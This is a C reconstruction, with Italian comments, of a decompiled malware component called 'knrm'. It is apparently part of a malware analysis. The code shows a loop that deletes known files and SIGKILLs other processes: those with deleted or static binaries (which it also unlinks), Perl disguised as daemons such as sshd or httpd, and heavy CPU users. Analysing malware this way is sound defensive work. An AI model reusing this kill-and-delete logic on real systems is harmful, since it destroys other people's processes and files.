/*
 * knrm: ciclo principale e uccisione dei processi
 *
 * Ricostruzione leggibile dal dump Ghidra: NON è il sorgente originale e non è
 * pensata per essere compilata. Nomi e commenti sono dell'analista.
 * Dump grezzo: ../decompiled/a8c6ea842d9bd64d_knrm_x64.c
 * Le funzioni di pulizia dei file sono in 04_killer_files_and_whitelist.c.
 */

#define PASSES        300
#define CPU_LIMIT_PCT 30.0

/* argv[0] usati da script perl che si fingono demoni di sistema */
static const char *PERL_DISGUISES[] = {
    "ps", "https", "rsync", "/usr/sbin/acpid", "/usr/sbin/httpd -k start -DSSL",
    "/usr/local/apache/bin/httpd -DSSL", "/sbin/klogd -c 1 -x -x", "/usr/sbin/cron",
    "/usr/sbin/sshd", "/usr/sbin/sshd -i", "/usr/sbin/apache2 -k start",
    "/usr/sbin/sshd -D", "/usr/sbin/httpd", "/sbin/syslogd",
};

static void clean_filesystem(void)
{
    remove_known_files();          /* FUN_00400db7 */
    remove_known_home_files();     /* FUN_00400e1e */
    remove_known_dirs();           /* FUN_00400b77 */
    remove_known_home_dirs();      /* FUN_00400bc9 */
}

/* percentuale media di CPU dall'avvio del processo */
static double average_cpu(const proc_t *p)
{
    double ticks = p->utime + p->stime + p->cutime + p->cstime;
    return 100.0 * ticks / (system_uptime_s() * sysconf(_SC_CLK_TCK) - p->start_time);
}

/* FUN_0040105c: una passata completa. `spared` = PID di knrm e dei suoi antenati */
static void sweep(const pid_t *spared)
{
    clean_filesystem();

    for (proc_t *p = first_process(); p; p = next_process()) {
        if (p->pid == 1 || p->pid == getpid() || p->pid == getppid() || contains(spared, p->pid))
            continue;

        char exe[8192];
        if (!read_exe_link(p->pid, exe)) {
            strcpy(exe, "UnKn0wn_b!n4ry_p4th");   /* poi solo controllo CPU */
        } else {
            /* 1. eseguibile cancellato dal disco */
            if (strstr(exe, "(deleted)")) {
                if (!strstr(exe, ".#prelink#.") && !strchr(exe, ';'))
                    kill(p->pid, SIGKILL);
                continue;
            }
            /* 2. binario statico: kill e cancellazione, salvo whitelist */
            if (elf_linkage(exe) == STATIC) {
                if (!static_is_whitelisted(exe)) {
                    kill(p->pid, SIGKILL);
                    clear_immutable(exe);
                    unlink(exe);
                }
                continue;
            }
            /* 3. perl mascherato */
            if (!strcmp(exe, "/usr/bin/perl") && p->cmdline &&
                equals_any(p->cmdline[0], PERL_DISGUISES)) {
                kill(p->pid, SIGKILL);
                continue;
            }
        }

        /* 4. consumo di CPU */
        if (average_cpu(p) > CPU_LIMIT_PCT && !cpu_is_whitelisted(p->comm, exe))
            kill(p->pid, SIGKILL);
    }

    clean_filesystem();            /* seconda pulizia dopo i kill */
}

/* FUN_00401935 (usa FUN_00401810 e FUN_00401786 per risalire l'albero) */
int main(void)
{
    pid_t *spared = own_pid_and_ancestors();
    for (int i = 0; i < PASSES; i++)
        sweep(spared);
    free(spared);
    return 0;
}
